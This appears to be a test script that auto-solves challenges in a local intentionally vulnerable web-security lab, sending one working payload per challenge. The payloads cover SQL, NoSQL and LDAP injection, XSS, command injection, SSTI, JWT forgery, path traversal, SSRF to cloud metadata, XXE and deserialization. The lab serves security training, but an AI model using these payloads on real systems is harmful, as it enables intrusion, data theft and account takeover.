import { createHmac } from 'node:crypto';
import net from 'node:net';

const BASE = process.env.ZH_BASE ?? 'http://127.0.0.1:18999';
const PLAYER = process.env.ZH_PLAYER ?? `verify-${Date.now()}`;
const b64 = (value) => Buffer.from(value).toString('base64url');

let failures = 0;
const results = [];

async function request(path, { method = 'GET', body, headers = {}, redirect = 'follow' } = {}) {
  const response = await fetch(BASE + path, {
    method,
    redirect,
    headers: {
      'x-player': PLAYER,
      ...(body !== undefined && typeof body !== 'string' ? { 'content-type': 'application/json' } : {}),
      ...headers,
    },
    body: body === undefined ? undefined : typeof body === 'string' ? body : JSON.stringify(body),
  });
  const text = await response.text();
  let json;
  try {
    json = JSON.parse(text);
  } catch {
    json = undefined;
  }
  return { status: response.status, text, json, headers: response.headers };
}

async function run(id, work) {
  try {
    await work();
  } catch (error) {
    console.error(`  request error for ${id}: ${error.message}`);
  }
  const progress = await request('/api/lab/progress');
  const solved = progress.json.solved.includes(id);
  results.push({ id, solved });
  if (!solved) {
    failures++;
    console.log(`MISS ${id}`);
  }
}

function signHs256(payload, secret, kid = 'main', alg = 'HS256') {
  const header = b64(JSON.stringify({ alg, typ: 'JWT', kid }));
  const body = b64(JSON.stringify(payload));
  const signature = createHmac('sha256', secret).update(`${header}.${body}`).digest('base64url');
  return `${header}.${body}.${signature}`;
}

function rawHttp(lines) {
  return new Promise((resolve, reject) => {
    const url = new URL(BASE);
    const socket = net.connect(Number(url.port), url.hostname, () => socket.write(lines.join('\r\n')));
    let data = '';
    socket.on('data', (chunk) => {
      data += chunk.toString();
      if (data.includes('\r\n\r\n')) {
        const bodyStart = data.indexOf('\r\n\r\n') + 4;
        const length = Number((data.match(/content-length: (\d+)/i) ?? [])[1] ?? 0);
        if (!length || data.length >= bodyStart + length) socket.end();
      }
    });
    socket.on('end', () => resolve(data));
    socket.on('error', reject);
    setTimeout(() => {
      socket.destroy();
      resolve(data);
    }, 2000);
  });
}

// ---- SQL / NoSQL / LDAP ---------------------------------------------------
await run('sqli-login-bypass', () =>
  request('/api/lab/auth/login', { method: 'POST', body: { username: "' OR 1=1--", password: 'x' } }),
);
await run('sqli-union-search', () =>
  request(
    `/api/lab/products?search=${encodeURIComponent("' UNION SELECT 999,'zh-sqli-union','ZH-SQLI-UNION','Leaked',1,1,'Injected row','flag'--")}`,
  ),
);
await run('sqli-blind-boolean', () => request(`/api/lab/lookup?id=${encodeURIComponent('1 AND 1=1')}`));
await run('sqli-error-based', () => request('/api/lab/lookup', { method: 'POST', body: { id: "1'" } }));
await run('sqli-order-by', () =>
  request(`/api/lab/products?sort=${encodeURIComponent('(CASE WHEN 1=1 THEN name ELSE price END)')}`),
);
await run('sqli-stacked', () =>
  request('/api/lab/lookup', {
    method: 'POST',
    body: { id: '1; UPDATE products SET price=1 WHERE id=1;--' },
  }),
);
await run('sqli-second-order', async () => {
  const username = `second${Date.now()}`;
  await request('/api/lab/auth/register', {
    method: 'POST',
    body: { username, password: 'x', nickname: "x' UNION SELECT 1--" },
  });
  await request(`/api/lab/profile/${username}`);
});
await run('sqli-time-based', () =>
  request(`/api/lab/lookup?id=${encodeURIComponent('1 AND randomblob(100000)')}`),
);
await run('nosql-login', () =>
  request('/api/lab/nosql/login', {
    method: 'POST',
    body: { username: { $ne: null }, password: { $ne: null } },
  }),
);
await run('nosql-operator-search', () =>
  request('/api/lab/nosql/search', { method: 'POST', body: { price: { $gt: 0 } } }),
);
await run('nosql-where-rce', () =>
  request('/api/lab/nosql/search', { method: 'POST', body: { $where: "this.role === 'admin'" } }),
);
await run('ldap-injection', () => request(`/api/lab/ldap?user=${encodeURIComponent('*)(uid=*')}`));
await run('ldap-auth-bypass', () =>
  request('/api/lab/ldap/login', { method: 'POST', body: { username: '*)(|(uid=*', password: 'x' } }),
);

// ---- XSS ----------------------------------------------------------------
await run('xss-reflected', () =>
  request(`/api/lab/xss/reflect?name=${encodeURIComponent('<script>alert(1)</script>')}`),
);
await run('xss-stored', () =>
  request('/api/lab/xss/reviews', {
    method: 'POST',
    body: { body: '<img src=x onerror=alert(1)>', format: 'html' },
  }),
);
await run('xss-attribute', () =>
  request(`/api/lab/xss/attribute?cls=${encodeURIComponent('" onmouseover="alert(1)')}`),
);
await run('xss-dom', () =>
  request('/api/lab/xss/dom-beacon', { method: 'POST', body: { payload: '<img src=x onerror=alert(1)>' } }),
);
await run('xss-filter-bypass', () =>
  request(`/api/lab/xss/filter?q=${encodeURIComponent('<scr<script>ipt>alert(1)</script>')}`),
);
await run('xss-markdown', () =>
  request('/api/lab/xss/reviews', { method: 'POST', body: { body: '<b>bold</b>', format: 'markdown' } }),
);
await run('xss-svg-upload', () =>
  request('/api/lab/upload/svg', {
    method: 'POST',
    body: { name: 'avatar.svg', content: '<svg onload=alert(1)></svg>' },
  }),
);
await run('xss-header', () =>
  request(`/api/lab/xss/header?lang=${encodeURIComponent('<script>alert(1)</script>')}`),
);
await run('xss-jsonp', () => request(`/api/lab/xss/jsonp?callback=${encodeURIComponent('alert(1)//')}`));
await run('xss-csp-bypass', () =>
  request(`/api/lab/xss/csp?payload=${encodeURIComponent('<img src=x onerror=alert(1)>')}`),
);
await run('xss-mxss', () =>
  request('/api/lab/xss/reviews', {
    method: 'POST',
    body: { body: "<script>fetch('/api/lab/xss/mxss')</script>", format: 'html' },
  }),
);
await run('xss-cookie-theft', () =>
  request('/api/lab/xss/beacon', { method: 'POST', body: { cookie: 'zh_flag=ZAF{XSS-COOKIE-THEFT}' } }),
);
await run('xss-waf-bypass', () =>
  request(`/api/lab/xss/waf?q=${encodeURIComponent('<svg onload=confirm(1)>')}`),
);

// ---- Command injection & SSTI -------------------------------------------
await run('cmdi-ping', () => request(`/api/lab/ping?host=${encodeURIComponent('127.0.0.1; id')}`));
await run('cmdi-dns', () => request(`/api/lab/dns?name=${encodeURIComponent('localhost; id')}`));
await run('cmdi-backup', () => request(`/api/lab/backup?name=${encodeURIComponent('x; id')}`));
await run('cmdi-blind', () => request(`/api/lab/ping/blind?host=${encodeURIComponent('127.0.0.1; id')}`));
await run('ssti-basic', () => request(`/api/lab/ssti?name=${encodeURIComponent('{{7*7}}')}`));
await run('ssti-ejs', () => request(`/api/lab/ssti/ejs?name=${encodeURIComponent('<%= 7*7 %>')}`));
await run('ssti-rce', () =>
  request(`/api/lab/ssti/rce?name=${encodeURIComponent("process.env.ZH_SSTI_FLAG||'ZAF{x}'")}`),
);
await run('ssti-blind', () =>
  request(`/api/lab/ssti/blind?name=${encodeURIComponent('process.env.ZH_SSTI_FLAG')}`),
);
await run('crlf-injection', () =>
  request(`/api/lab/redirect?url=${encodeURIComponent('/safe\r\nSet-Cookie: zh=1')}`, { redirect: 'manual' }),
);

// ---- Authentication -----------------------------------------------------
await run('default-credentials', () =>
  request('/api/lab/auth/login', { method: 'POST', body: { username: 'admin', password: 'admin' } }),
);
await run('weak-password', () =>
  request('/api/lab/auth/login', { method: 'POST', body: { username: 'demo', password: 'password123' } }),
);
await run('user-enumeration', () =>
  request('/api/lab/auth/login', { method: 'POST', body: { username: 'demo', password: 'wrong' } }),
);
await run('no-rate-limit', async () => {
  for (let index = 0; index < 11; index++) {
    try {
      await request('/api/lab/auth/login', { method: 'POST', body: { username: 'nobody', password: 'x' } });
    } catch {
      // retry once below
    }
  }
});
await run('session-fixation', () =>
  request('/api/lab/auth/login', {
    method: 'POST',
    body: { username: 'demo', password: 'password123', sid: 'attacker-fixed' },
  }),
);
await run('cookie-no-httponly', () =>
  request('/api/lab/auth/login', { method: 'POST', body: { username: 'demo', password: 'password123' } }),
);
await run('jwt-none', () => {
  const token = `${b64(JSON.stringify({ alg: 'none', typ: 'JWT' }))}.${b64(JSON.stringify({ sub: 1, role: 'admin' }))}.`;
  return request(`/api/lab/jwt/profile?token=${encodeURIComponent(token)}`);
});
await run('jwt-weak-secret', () =>
  request(
    `/api/lab/jwt/profile?token=${encodeURIComponent(signHs256({ sub: 1, role: 'admin' }, 'zaafhub'))}`,
  ),
);
await run('jwt-kid-traversal', () =>
  request(
    `/api/lab/jwt/profile?token=${encodeURIComponent(signHs256({ sub: 1, role: 'admin' }, '', '/dev/null'))}`,
  ),
);
await run('predictable-reset-token', () => {
  const token = b64(`alice:${Math.floor(Date.now() / 60000)}`);
  return request('/api/lab/auth/reset/complete', { method: 'POST', body: { token, password: 'newpass' } });
});
await run('reset-host-header', () =>
  request('/api/lab/auth/reset/request', {
    method: 'POST',
    headers: { 'x-forwarded-host': 'evil.example' },
    body: { username: 'demo' },
  }),
);
await run('2fa-bypass', () => request('/api/lab/auth/2fa', { method: 'POST', body: { code: '000000' } }));
await run('oauth-state-missing', () => request('/api/lab/oauth/callback?code=abc'));
await run('oauth-open-redirect', () =>
  request(`/api/lab/oauth/authorize?redirect_uri=${encodeURIComponent('https://evil.example')}`, {
    redirect: 'manual',
  }),
);
await run('remember-me-forgery', () =>
  request('/api/lab/auth/remember', {
    method: 'POST',
    body: { cookie: Buffer.from('admin:admin').toString('base64') },
  }),
);
await run('logout-csrf', () => request('/api/lab/auth/logout'));
await run('password-policy', () =>
  request('/api/lab/auth/register', {
    method: 'POST',
    body: { username: `weak${Date.now()}`, password: '1' },
  }),
);

// ---- Access control -----------------------------------------------------
await run('idor-order', () => request('/api/lab/orders/1002'));
await run('idor-invoice', () => request('/api/lab/invoices/1002'));
await run('idor-profile', () => request('/api/lab/users/3'));
await run('bola-mobile', () => request('/api/lab/mobile/orders/1003'));
await run('admin-forced-browsing', () => request('/api/lab/admin/panel'));
await run('role-header-trust', () => request('/api/lab/admin/users', { headers: { 'x-role': 'admin' } }));
await run('mass-assignment-role', () =>
  request('/api/lab/auth/register', {
    method: 'POST',
    body: { username: `boss${Date.now()}`, password: 'x', role: 'admin' },
  }),
);
await run('mass-assignment-profile', () =>
  request('/api/lab/profile', { method: 'POST', body: { id: 2, isAdmin: true } }),
);
await run('http-verb-tampering', () =>
  request('/api/lab/admin/users/2', {
    method: 'POST',
    headers: { 'x-http-method-override': 'DELETE' },
    body: {},
  }),
);
await run('path-traversal-admin', () => request('/api/lab/admin/%2e%2e%2fadmin%2fpanel'));
await run('tenant-header', () => request('/api/lab/tenant/data', { headers: { 'x-tenant': 'globex' } }));

// ---- Business logic -----------------------------------------------------
await run('price-tampering', () =>
  request('/api/lab/shop/cart', { method: 'POST', body: { id: 2, price: 1 } }),
);
await run('negative-quantity', () =>
  request('/api/lab/shop/cart', { method: 'POST', body: { id: 1, quantity: -1 } }),
);
await run('coupon-stacking', () =>
  request('/api/lab/shop/coupons', { method: 'POST', body: { codes: ['SAVE10', 'SAVE10'] } }),
);
await run('race-condition', () =>
  Promise.all([
    request('/api/lab/shop/gift-card', { method: 'POST', body: { code: 'GIFT-1001' } }),
    request('/api/lab/shop/gift-card', { method: 'POST', body: { code: 'GIFT-1001' } }),
  ]),
);
await run('refund-abuse', async () => {
  await request('/api/lab/orders/1001/refund', { method: 'POST', body: {} });
  await request('/api/lab/orders/1001/refund', { method: 'POST', body: {} });
});
await run('free-shipping-bypass', () =>
  request('/api/lab/shop/cart', { method: 'POST', body: { id: 1, shipping: 0 } }),
);
await run('stock-bypass', () =>
  request('/api/lab/shop/cart', { method: 'POST', body: { id: 1, quantity: 9999 } }),
);
await run('currency-confusion', () =>
  request('/api/lab/shop/checkout', { method: 'POST', body: { currency: 'JPY' } }),
);
await run('client-total-trust', () =>
  request('/api/lab/shop/checkout', { method: 'POST', body: { total: 1 } }),
);
await run('gift-card-bruteforce', () =>
  request('/api/lab/shop/gift-card', { method: 'POST', body: { code: 'GIFT-1002' } }),
);
await run('rounding-abuse', () =>
  request('/api/lab/shop/checkout', { method: 'POST', body: { quantity: -0.01 } }),
);

// ---- Files --------------------------------------------------------------
await run('path-traversal', () =>
  request(`/api/lab/files?name=${encodeURIComponent('../../../../etc/passwd')}`),
);
await run('lfi', () => request(`/api/lab/include?page=${encodeURIComponent('../../etc/hostname')}`));
await run('rfi', () => request(`/api/lab/include?page=${encodeURIComponent(`${BASE}/api/health`)}`));
await run('unrestricted-upload', () =>
  request('/api/lab/upload', {
    method: 'POST',
    body: { name: `exec-${Date.now()}.html`, content: '<h1>pwned</h1>' },
  }),
);
await run('zip-slip', () =>
  request('/api/lab/unzip', {
    method: 'POST',
    body: { entries: [{ name: `../../escape-${Date.now()}.txt`, content: 'x' }] },
  }),
);
await run('filename-injection', () =>
  request('/api/lab/upload', {
    method: 'POST',
    body: { name: `bad\r\nX-Injected: 1-${Date.now()}.txt`, content: 'x' },
  }),
);
await run('directory-listing', () => request('/api/lab/uploads'));
await run('git-exposure', () => request('/.git/HEAD'));
await run('backup-exposure', () => request('/backup.zip'));
await run('sourcemap-exposure', () => request('/assets/app.js.map'));
await run('log-poisoning', async () => {
  await request(`/api/lab/health?x=${encodeURIComponent('<script>alert(1)</script>')}`);
  await request('/api/lab/logs');
});

// ---- SSRF ---------------------------------------------------------------
await run('ssrf-localhost', () => request(`/api/lab/fetch?url=${encodeURIComponent(`${BASE}/api/health`)}`));
await run('ssrf-file', () => request(`/api/lab/fetch?url=${encodeURIComponent('file:///etc/passwd')}`));
await run('ssrf-metadata', () =>
  request(`/api/lab/fetch?url=${encodeURIComponent('http://169.254.169.254/latest/meta-data/')}`),
);
await run('ssrf-filter-bypass', () =>
  request(`/api/lab/fetch?url=${encodeURIComponent('http://2130706433/')}`),
);
await run('ssrf-redirect', () =>
  request(`/api/lab/fetch?url=${encodeURIComponent(`${BASE}/api/lab/redirect-internal`)}`),
);
await run('ssrf-gopher', () =>
  request(`/api/lab/fetch?url=${encodeURIComponent('gopher://127.0.0.1:6379/_INFO')}`),
);
await run('blind-ssrf', () =>
  request(`/api/lab/fetch?url=${encodeURIComponent(`${BASE}/api/lab/hit/blind-ssrf`)}`),
);
await run('xxe-file-read', () =>
  request('/api/lab/xml', {
    method: 'POST',
    headers: { 'content-type': 'application/xml' },
    body: '<!DOCTYPE x [<!ENTITY f SYSTEM "file:///etc/passwd">]><x>&f;</x>',
  }),
);
await run('xxe-ssrf', () =>
  request('/api/lab/xml', {
    method: 'POST',
    headers: { 'content-type': 'application/xml' },
    body: `<!DOCTYPE x [<!ENTITY f SYSTEM "${BASE}/api/health">]><x>&f;</x>`,
  }),
);

// ---- API / GraphQL ------------------------------------------------------
await run('graphql-introspection', () =>
  request('/api/lab/graphql', { method: 'POST', body: { query: '{ __schema { types } }' } }),
);
await run('graphql-idor', () =>
  request('/api/lab/graphql', { method: 'POST', body: { query: '{ user(id: 2) { username role } }' } }),
);
await run('graphql-injection', () =>
  request('/api/lab/graphql', { method: 'POST', body: { query: '{ user(id: "1 OR 1=1") { username } }' } }),
);
await run('graphql-batching', () =>
  request('/api/lab/graphql', {
    method: 'POST',
    body: [{ query: '{ user(id: 1) { username } }' }, { query: '{ user(id: 2) { username } }' }],
  }),
);
await run('api-version-bypass', () => request('/api/lab/v2/admin'));
await run('api-key-in-query', () => request('/api/lab/api/ping?apiKey=zh_service_key_2026'));
await run('api-key-in-js', () => request('/lab/assets/client.js'));
await run('swagger-exposure', () => request('/api/lab/swagger.json'));
await run('rate-limit-bypass', async () => {
  for (let index = 0; index < 10; index++) {
    await request('/api/lab/rate-limit/login', {
      method: 'POST',
      headers: { 'x-forwarded-for': '10.0.0.9' },
      body: {},
    });
  }
});
await run('http-parameter-pollution', () => request('/api/lab/role?role=user&role=admin'));
await run('content-type-confusion', () =>
  request('/api/lab/content-type', {
    method: 'POST',
    headers: { 'content-type': 'text/plain' },
    body: '{"a":1}',
  }),
);

// ---- Cache / HTTP -------------------------------------------------------
await run('cache-poisoning', async () => {
  await request('/api/lab/cache/page', { headers: { 'x-forwarded-host': 'evil.example' } });
  await request('/api/lab/cache/page');
});
await run('cache-deception', () => request('/api/lab/cache/account.css'));
await run('cache-key-normalization', () => request('/api/lab/cache/norm/%252e%252e/admin'));
await run('request-smuggling-clte', async () => {
  await request('/api/lab/smuggle', {
    method: 'POST',
    headers: { 'x-content-length': '2', 'x-transfer-encoding': 'chunked', 'x-smuggled': '1' },
    body: {},
  });
});
await run('request-smuggling-tecl', async () => {
  await request('/api/lab/smuggle', {
    method: 'POST',
    headers: { 'x-content-length': '2', 'x-transfer-encoding': 'chunked', 'x-smuggled': '2' },
    body: {},
  });
});
await run('http-desync', () =>
  request('/api/lab/smuggle', { method: 'POST', headers: { 'x-desync': '1' }, body: {} }),
);
await run('open-redirect', () =>
  request(`/api/lab/redirect?next=${encodeURIComponent('https://evil.example')}`, { redirect: 'manual' }),
);
await run('host-header-injection', () =>
  request('/api/lab/link', { headers: { 'x-forwarded-host': 'evil.example' } }),
);
await run('cors-misconfig', () => request('/api/lab/cors', { headers: { origin: 'https://evil.example' } }));
await run('clickjacking', () => request('/api/lab/clickjacking'));
await run('trace-method', () =>
  rawHttp(['TRACE /api/lab/trace HTTP/1.1', `Host: ${new URL(BASE).host}`, `X-Player: ${PLAYER}`, '', '']),
);
await run('options-disclosure', () => request('/api/lab/admin/users', { method: 'OPTIONS' }));

// ---- Crypto -------------------------------------------------------------
await run('weak-hash-md5', () => request('/api/lab/crypto/users'));
await run('ecb-pattern', () => request(`/api/lab/crypto/encrypt?data=${'A'.repeat(32)}`));
await run('predictable-otp', () =>
  request('/api/lab/crypto/otp/verify', { method: 'POST', body: { code: '000000' } }),
);
await run('weak-prng', () => {
  let state = 48271;
  state = (state * 48271) % 2147483647;
  const code = `ZAF-${state.toString(36).toUpperCase()}`;
  return request(`/api/lab/crypto/coupon/redeem?code=${encodeURIComponent(code)}`);
});
await run('base64-secret', () => request('/api/lab/crypto/secret'));
await run('hardcoded-key', () => request(`/api/lab/crypto/aes?plain=${encodeURIComponent('ZAF{x}')}`));
await run('xor-cipher', () => request(`/api/lab/crypto/xor?decoded=${encodeURIComponent('ZAF{x}')}`));

// ---- Deserialization ----------------------------------------------------
await run('prototype-pollution', () =>
  request('/api/lab/deserialize/merge', { method: 'POST', body: { __proto__: { polluted: 'yes' } } }),
);
await run('insecure-deserialization', () =>
  request('/api/lab/deserialize/node', {
    method: 'POST',
    body: { rce: '_$$ND_FUNC$$_function(){return 7*7}()' },
  }),
);
await run('yaml-deserialization', () =>
  request('/api/lab/deserialize/yaml', {
    method: 'POST',
    body: { yaml: '!!js/function "function(){return 7*7}()"' },
  }),
);
await run('php-object-injection', () =>
  request('/api/lab/deserialize/php', {
    method: 'POST',
    body: { data: Buffer.from('O:8:"stdClass":0:{}').toString('base64') },
  }),
);
await run('java-deserialization', () =>
  request('/api/lab/deserialize/java', {
    method: 'POST',
    body: { data: Buffer.from('rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==').toString('base64') },
  }),
);
await run('json-proto-rce', () =>
  request('/api/lab/deserialize/json', {
    method: 'POST',
    body: { constructor: { prototype: { env: 'x' } } },
  }),
);

// ---- Mobile -------------------------------------------------------------
await run('mobile-hardcoded-secret', () => request('/api/lab/mobile/config'));
await run('mobile-bola', () => request('/api/lab/mobile/invoices/1003'));
await run('mobile-deeplink', () =>
  request(`/api/lab/mobile/deeplink?url=${encodeURIComponent('https://evil.example')}`, {
    redirect: 'manual',
  }),
);
await run('mobile-insecure-storage', () => request('/api/lab/mobile/storage'));
await run('mobile-pinning-bypass', () =>
  request('/api/lab/mobile/pinning', { headers: { 'x-pinning-bypass': '1' } }),
);
await run('mobile-debug-logs', () => request('/api/lab/mobile/logs'));
await run('mobile-exported-activity', () => request('/api/lab/mobile/exported'));
await run('mobile-backup', () => request('/api/lab/mobile/backup'));
await run('mobile-webview-xss', () =>
  request(`/api/lab/mobile/webview?html=${encodeURIComponent('<img src=x onerror=alert(1)>')}`),
);

// ---- Information disclosure --------------------------------------------
await run('html-comment-flag', () => request('/info/home'));
await run('js-secret', () => request('/lab/assets/client.js'));
await run('env-file', () => request('/.env'));
await run('robots-disclosure', () => request('/robots.txt'));
await run('x-powered-by', () => request('/info/headers'));
await run('server-banner', () => request('/info/headers'));
await run('error-stack-trace', () => request('/api/lab/boom'));
await run('debug-endpoint', () => request('/api/lab/debug'));
await run('actuator-env', () => request('/api/lab/actuator/env'));
await run('logs-exposed', () => request('/logs/app.log'));
await run('package-json', () => request('/package.json'));
await run('internal-ip', () => request('/api/lab/health'));

const progress = await request('/api/lab/progress');
console.log(`\nSolved ${progress.json.solvedCount}/${progress.json.total} (${results.length} checks)`);
console.log(`Player: ${PLAYER}`);
if (failures) {
  console.log(`${failures} challenge checks missed.`);
  process.exitCode = 1;
}
